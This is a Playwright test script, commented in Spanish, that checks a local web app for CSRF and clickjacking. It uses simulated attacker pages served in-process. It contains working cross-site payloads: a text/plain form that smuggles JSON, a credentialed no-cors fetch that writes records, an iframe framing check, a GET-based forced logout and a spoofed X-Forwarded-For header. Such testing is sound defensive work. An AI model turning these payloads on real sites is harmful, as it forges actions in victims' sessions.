// CSRF y framing desde un sitio ajeno simulado (http://evil.test, servido por Playwright con page.route: no abre puertos).
const { chromium } = require('playwright');
const B = 'http://localhost:4002';
(async () => {
  const b = await chromium.launch();
  const ctx = await b.newContext({ extraHTTPHeaders: { 'X-Forwarded-For': '19.0.0.1' } });
  const p = await ctx.newPage();
  await p.goto(B + '/login'); await p.fill('input[name=clave]', 'prueba');
  await Promise.all([p.waitForNavigation(), p.press('input[name=clave]', 'Enter')]);
  await ctx.route('http://evil.test/**', r => r.fulfill({ contentType: 'text/html', body: `
    <form id=f method=POST action="${B}/api/write" enctype="text/plain">
      <input name='{"ops":[{"k":"c","op":"set","col":"mov","id":"csrf-form","data":{"t":"egr","monto":1,"x":"' value='"}}]}'>
    </form>
    <iframe id=fr src="${B}/" width=400 height=300></iframe>
    <script>
      fetch("${B}/api/write",{method:"POST",mode:"no-cors",credentials:"include",headers:{"Content-Type":"text/plain"},body:JSON.stringify({ops:[{k:"c2",op:"set",col:"mov",id:"csrf-fetch",data:{t:"egr",monto:1}}]})});
      setTimeout(()=>document.getElementById('f').submit(),1500);
    </script>` }));
  const e = await ctx.newPage();
  await e.goto('http://evil.test/'); await e.waitForTimeout(1200);
  const fr = e.frames().find(f => f.url().startsWith(B));
  console.log('iframe cargó:', fr ? fr.url() : 'no', '| contenido:', fr ? (await fr.content()).includes('clave') ? 'pantalla de login (sin cookie)' : 'APP CON SESIÓN' : '');
  await e.waitForTimeout(2500);
  console.log('respuesta al form POST cross-site:', e.url(), (await e.content()).slice(0, 120).replace(/\n/g, ' '));
  const docs = await p.evaluate(() => fetch('/api/docs?since=0').then(r => r.json()));
  const ids = docs.docs.map(d => d.id).filter(i => i.startsWith('csrf'));
  console.log('registros CSRF creados:', ids.length ? ids : 'ninguno');
  // logout CSRF por GET de nivel superior
  const e2 = await ctx.newPage(); await ctx.route('http://evil2.test/**', r => r.fulfill({ contentType: 'text/html', body: `<script>location="${B}/salir"</script>` }));
  await e2.goto('http://evil2.test/'); await e2.waitForTimeout(1000);
  const st = await p.evaluate(() => fetch('/api/docs?since=0').then(r => r.status));
  console.log('tras visitar evil2 (navegación a /salir): estado de /api/docs =', st);
  await b.close();
})();
